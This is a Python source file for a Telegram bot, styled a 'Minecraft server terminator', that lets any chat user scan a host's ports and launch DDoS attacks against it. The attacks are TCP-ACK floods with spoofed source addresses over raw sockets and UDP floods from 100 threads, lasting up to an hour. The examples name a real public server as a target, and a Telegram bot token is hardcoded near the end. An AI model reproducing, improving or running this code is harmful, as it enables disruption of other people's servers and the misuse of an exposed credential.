import asyncio
import socket
import random
import time
import threading
import struct
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import logging

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class MinecraftDDoSBot:
    def __init__(self, token):
        self.token = token
        self.attacks = {}
        self.running_attacks = {}
        
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user = update.effective_user
        
        welcome_text = f"""
🌌 *MINECRAFT SERVER TERMINATOR* 🌌

╔══════════════════════════════════╗
║        🚀 QUANTUM DDOS BOT       ║
║      Advanced Attack System      ║
╚══════════════════════════════════╝

*Welcome {user.first_name}!* 👋

⚡ *PROFESSIONAL MINECRAFT DDOS*
🎯 *Dual Attack Methods*
🔥 *High Performance Engine*

📡 *Available Commands:*
• `/check <ip>` - Scan server status
• `/spam <method> <host> <time> <port>` - Launch attack
• `/status` - Monitor attacks  
• `/stop` - Emergency shutdown

🎮 *Attack Methods:*
• *TCP-ACK* - Connection exhaustion
• *UDPHex* - Raw packet flood

⚙️ *Default Settings:*
• Threads: `100` 
• Packet Size: `1472 bytes`
• Auto optimization

💀 *Example:*
`/check 192.168.1.1`
`/spam tcp-ack mc.hypixel.net 60 25565`
`/spam udphex play.example.com 120 25565`

🌐 *Network Dominance Activated*
        """
        await update.message.reply_text(welcome_text, parse_mode='Markdown')

    async def check(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Check if server is responsive"""
        if not context.args:
            await update.message.reply_text(
                "❌ *Usage:* `/check <ip>`\n"
                "💡 *Example:* `/check 192.168.1.1`",
                parse_mode='Markdown'
            )
            return
        
        ip = context.args[0]
        
        try:
            await update.message.reply_text(f"🔍 *Scanning Server:* `{ip}`", parse_mode='Markdown')
            
            # Test multiple ports
            ports = [25565, 80, 443, 22, 21, 19132]
            results = []
            
            for port in ports:
                status = await self.test_port(ip, port)
                results.append(f"• *Port {port}:* {status}")
            
            result_text = f"""
📊 *SERVER SCAN RESULTS*

🎯 *Target:* `{ip}`
⏰ *Scan Time:* {time.strftime('%H:%M:%S')}

📡 *Port Status:*
{chr(10).join(results)}

🌐 *Summary:*
• Server appears to be **{'🟢 ONLINE' if any('OPEN' in r for r in results) else '🔴 OFFLINE'}**
• Minecraft port **{'🟢 ACTIVE' if any('25565' in r and 'OPEN' in r for r in results) else '🔴 INACTIVE'}**

💀 *Ready for termination*
            """
            
            await update.message.reply_text(result_text, parse_mode='Markdown')
            
        except Exception as e:
            await update.message.reply_text(f"❌ *Scan Failed:* `{str(e)}`", parse_mode='Markdown')

    async def test_port(self, ip, port, timeout=3):
        """Test if port is open"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            sock.close()
            
            if result == 0:
                return "🟢 OPEN"
            else:
                return "🔴 CLOSED"
        except:
            return "⚪ TIMEOUT"

    def tcp_ack_flood(self, host, port, duration, attack_id):
        """TCP-ACK Flood Attack"""
        start_time = time.time()
        end_time = start_time + duration
        packet_count = 0
        
        self.running_attacks[attack_id].update({
            'packets_sent': 0,
            'status': 'running'
        })
        
        def ack_thread(thread_id):
            nonlocal packet_count
            local_count = 0
            
            while time.time() < end_time and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    # Create raw socket for TCP-ACK
                    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                    
                    # Generate random source IP
                    src_ip = f"{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}"
                    src_port = random.randint(1024, 65535)
                    
                    # TCP ACK packet
                    ip_header = self.create_ip_header(src_ip, host)
                    tcp_header = self.create_tcp_header(src_port, port, 'ACK')
                    
                    packet = ip_header + tcp_header
                    sock.sendto(packet, (host, 0))
                    
                    local_count += 1
                    packet_count += 1
                    
                    # Update every 100 packets
                    if local_count % 100 == 0:
                        self.running_attacks[attack_id]['packets_sent'] = packet_count
                        
                except Exception as e:
                    # Fallback to normal socket
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        sock.connect((host, port))
                        sock.close()
                        local_count += 1
                        packet_count += 1
                    except:
                        pass
            
            self.running_attacks[attack_id]['packets_sent'] = packet_count
        
        # Launch 100 threads for TCP-ACK flood
        threads = []
        for i in range(100):
            thread = threading.Thread(target=ack_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        for thread in threads:
            thread.join()
        
        self.running_attacks[attack_id]['status'] = 'completed'
        return packet_count

    def udp_hex_flood(self, host, port, duration, attack_id):
        """UDP Hex Flood Attack"""
        start_time = time.time()
        end_time = start_time + duration
        packet_count = 0
        
        self.running_attacks[attack_id].update({
            'packets_sent': 0,
            'status': 'running'
        })
        
        def udp_thread(thread_id):
            nonlocal packet_count
            local_count = 0
            
            while time.time() < end_time and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    
                    # Multiple hex payload variations
                    hex_payloads = [
                        bytes.fromhex("DEADBEEF" * 368),  # 1472 bytes
                        bytes.fromhex("C0DECAFE" * 368),
                        bytes.fromhex("FACEB00C" * 368),
                        bytes.fromhex("BAADF00D" * 368),
                        bytes.fromhex("CAFEBABE" * 368)
                    ]
                    
                    # Send multiple packets per iteration
                    for _ in range(5):
                        payload = random.choice(hex_payloads)
                        sock.sendto(payload, (host, port))
                        local_count += 1
                        packet_count += 1
                    
                    sock.close()
                    
                    # Update counter
                    if local_count % 500 == 0:
                        self.running_attacks[attack_id]['packets_sent'] = packet_count
                        
                except Exception as e:
                    continue
            
            self.running_attacks[attack_id]['packets_sent'] = packet_count
        
        # Launch 100 threads for UDP flood
        threads = []
        for i in range(100):
            thread = threading.Thread(target=udp_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        for thread in threads:
            thread.join()
        
        self.running_attacks[attack_id]['status'] = 'completed'
        return packet_count

    def create_ip_header(self, src_ip, dest_ip):
        """Create IP header for raw packets"""
        ip_ver = 4
        ip_ihl = 5
        ip_tos = 0
        ip_tot_len = 0
        ip_id = random.randint(1, 65535)
        ip_frag_off = 0
        ip_ttl = 255
        ip_proto = socket.IPPROTO_TCP
        ip_check = 0
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(dest_ip)
        
        ip_ihl_ver = (ip_ver << 4) + ip_ihl
        
        ip_header = struct.pack('!BBHHHBBH4s4s',
                               ip_ihl_ver, ip_tos, ip_tot_len,
                               ip_id, ip_frag_off, ip_ttl, ip_proto,
                               ip_check, ip_saddr, ip_daddr)
        return ip_header

    def create_tcp_header(self, src_port, dest_port, flags='ACK'):
        """Create TCP header"""
        tcp_source = src_port
        tcp_dest = dest_port
        tcp_seq = random.randint(0, 4294967295)
        tcp_ack_seq = 0
        tcp_doff = 5
        
        if flags == 'ACK':
            tcp_flags = 0x10  # ACK flag
        elif flags == 'SYN':
            tcp_flags = 0x02  # SYN flag
        else:
            tcp_flags = 0x10
            
        tcp_window = socket.htons(5840)
        tcp_check = 0
        tcp_urg_ptr = 0
        
        tcp_offset_res = (tcp_doff << 4) + 0
        
        tcp_header = struct.pack('!HHLLBBHHH',
                                tcp_source, tcp_dest, tcp_seq,
                                tcp_ack_seq, tcp_offset_res, tcp_flags,
                                tcp_window, tcp_check, tcp_urg_ptr)
        return tcp_header

    async def spam(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /spam command"""
        user = update.effective_user
        user_id = user.id
        
        if len(context.args) != 4:
            await update.message.reply_text(
                "❌ *Invalid Command Format*\n\n"
                "💀 *Usage:* `/spam <method> <host> <time> <port>`\n"
                "⚡ *Methods:* `tcp-ack`, `udphex`\n"
                "🎯 *Example:* `/spam tcp-ack mc.hypixel.net 60 25565`",
                parse_mode='Markdown'
            )
            return
        
        method, host, time_str, port_str = context.args
        
        try:
            duration = int(time_str)
            port = int(port_str)
            
            if duration > 3600:
                await update.message.reply_text("⏰ *Time limit:* Maximum 3600 seconds", parse_mode='Markdown')
                return
                
            if method.lower() not in ['tcp-ack', 'udphex']:
                await update.message.reply_text("❌ *Invalid method:* Use `tcp-ack` or `udphex`", parse_mode='Markdown')
                return
                
        except ValueError:
            await update.message.reply_text("🔢 *Invalid parameters:* Time and port must be numbers", parse_mode='Markdown')
            return
        
        # Resolve host to IP if needed
        try:
            if not host.replace('.', '').isdigit():
                ip = socket.gethostbyname(host)
            else:
                ip = host
        except:
            ip = host
        
        attack_id = f"{user_id}_{method}_{int(time.time())}"
        
        self.running_attacks[attack_id] = {
            'user_id': user_id,
            'method': method.upper(),
            'target': f"{ip}:{port}",
            'start_time': time.time(),
            'status': 'initializing'
        }
        
        # Send attack initiation message
        init_message = await update.message.reply_text(
            f"🚀 *QUANTUM ATTACK INITIATED*\n\n"
            f"```\n"
            f"▛▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▜\n"
            f"▌    🌌 ATTACK LAUNCH    ▐\n"
            f"▙▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▟\n"
            f"```\n"
            f"• *Method:* `{method.upper()}`\n"
            f"• *Target:* `{ip}:{port}`\n"
            f"• *Duration:* `{duration}s`\n"
            f"• *Threads:* `100`\n"
            f"• *Packet Size:* `1472 bytes`\n\n"
            f"🆔 `{attack_id}`\n"
            f"📡 *Status:* Initializing...",
            parse_mode='Markdown'
        )
        
        asyncio.create_task(
            self.execute_attack(update, context, method.lower(), ip, port, duration, attack_id, init_message.message_id)
        )

    async def execute_attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE, method, ip, port, duration, attack_id, message_id):
        """Execute the attack"""
        try:
            # Update to attacking status
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=f"⚡ *QUANTUM ATTACK ACTIVE*\n\n"
                     f"```\n"
                     f"▛▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▜\n"
                     f"▌    💥 ATTACKING NOW    ▐\n"
                     f"▙▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▟\n"
                     f"```\n"
                     f"• *Method:* `{method.upper()}`\n"
                     f"• *Target:* `{ip}:{port}`\n"
                     f"• *Duration:* `{duration}s`\n"
                     f"• *Threads:* `100`\n"
                     f"• *Packet Size:* `1472 bytes`\n\n"
                     f"🆔 `{attack_id}`\n"
                     f"📊 *Status:* **ATTACKING** 🔥\n"
                     f"🌐 *Sending packets...*",
                parse_mode='Markdown'
            )
            
            # Execute attack based on method
            if method == 'tcp-ack':
                total_packets = self.tcp_ack_flood(ip, port, duration, attack_id)
            else:  # udphex
                total_packets = self.udp_hex_flood(ip, port, duration, attack_id)
            
            # Calculate statistics
            packets_per_second = total_packets / duration if duration > 0 else 0
            total_data = (total_packets * 1472) / (1024 * 1024)  # MB
            
            # Send completion report
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=f"✅ *QUANTUM ATTACK COMPLETED*\n\n"
                     f"```\n"
                     f"▛▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▜\n"
                     f"▌    🎯 MISSION SUCCESS   ▐\n"
                     f"▙▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▟\n"
                     f"```\n"
                     f"• *Method:* `{method.upper()}`\n"
                     f"• *Target:* `{ip}:{port}`\n"
                     f"• *Duration:* `{duration}s`\n\n"
                     f"📊 *PERFORMANCE REPORT:*\n"
                     f"• Packets Sent: `{total_packets:,}`\n"
                     f"• Data Transferred: `{total_data:.2f} MB`\n"
                     f"• Speed: `{packets_per_second:.0f} pps`\n"
                     f"• Threads: `100`\n\n"
                     f"💀 *Server should experience:*\n"
                     f"• High latency & packet loss\n"
                     f"• Connection timeouts\n"
                     f"• Possible service disruption\n\n"
                     f"🌌 *Termination successful* ✅",
                parse_mode='Markdown'
            )
            
            if attack_id in self.running_attacks:
                del self.running_attacks[attack_id]
                
        except Exception as e:
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=f"❌ *ATTACK FAILED*\n\n"
                     f"🆔 `{attack_id}`\n"
                     f"📛 *Status:* **FAILED**\n"
                     f"🔧 *Error:* `{str(e)}`\n\n"
                     f"⚠️ Check target availability and try again",
                parse_mode='Markdown'
            )

    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Check attack status"""
        user_id = update.effective_user.id
        
        user_attacks = []
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                user_attacks.append(attack_info)
        
        if not user_attacks:
            await update.message.reply_text(
                "📊 *SYSTEM STATUS*\n\n"
                "✅ *No active attacks*\n"
                "🟢 *Bot ready for commands*\n\n"
                "💀 Use `/spam` to launch attack",
                parse_mode='Markdown'
            )
            return
        
        status_text = "📡 *ACTIVE ATTACKS*\n\n"
        for attack in user_attacks:
            elapsed = time.time() - attack['start_time']
            pps = attack.get('packets_sent', 0) / elapsed if elapsed > 0 else 0
            
            status_text += (
                f"```\n"
                f"▛▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▜\n"
                f"▌    ⚡ ACTIVE    ▐\n"
                f"▙▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▟\n"
                f"```\n"
                f"• *Method:* `{attack['method']}`\n"
                f"• *Target:* `{attack['target']}`\n"
                f"• *Elapsed:* `{elapsed:.1f}s`\n"
                f"• *Packets:* `{attack.get('packets_sent', 0):,}`\n"
                f"• *Speed:* `{pps:.0f} pps`\n"
                f"• *Threads:* `100`\n\n"
            )
        
        await update.message.reply_text(status_text, parse_mode='Markdown')

    async def stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Stop all attacks"""
        user_id = update.effective_user.id
        
        stopped_count = 0
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                attack_info['status'] = 'stopped'
                stopped_count += 1
        
        if stopped_count > 0:
            await update.message.reply_text(
                f"🛑 *EMERGENCY STOP*\n\n"
                f"✅ Terminated `{stopped_count}` attacks\n"
                f"🔒 All operations stopped\n"
                f"🟢 System secured",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text(
                "ℹ️ *SYSTEM INFO*\n\n"
                "No active attacks found\n"
                "System is currently idle",
                parse_mode='Markdown'
            )

    def run(self):
        """Start the bot"""
        application = Application.builder().token(self.token).build()
        
        # Add command handlers
        application.add_handler(CommandHandler("start", self.start))
        application.add_handler(CommandHandler("check", self.check))
        application.add_handler(CommandHandler("spam", self.spam))
        application.add_handler(CommandHandler("status", self.status))
        application.add_handler(CommandHandler("stop", self.stop))
        
        # Start the bot
        print("🌌 Quantum DDoS Bot - Advanced System Activated")
        print("⚡ TCP-ACK & UDPHex Methods | 🎯 100 Threads | 🔥 1472 Byte Packets")
        application.run_polling()

# Bot Activation
if __name__ == "__main__":
    BOT_TOKEN = "8458872310:AAFLv38vIePwGrl8ccSGK-eDX2FS2Jcmj4E"
    
    bot = MinecraftDDoSBot(BOT_TOKEN)
    bot.run()
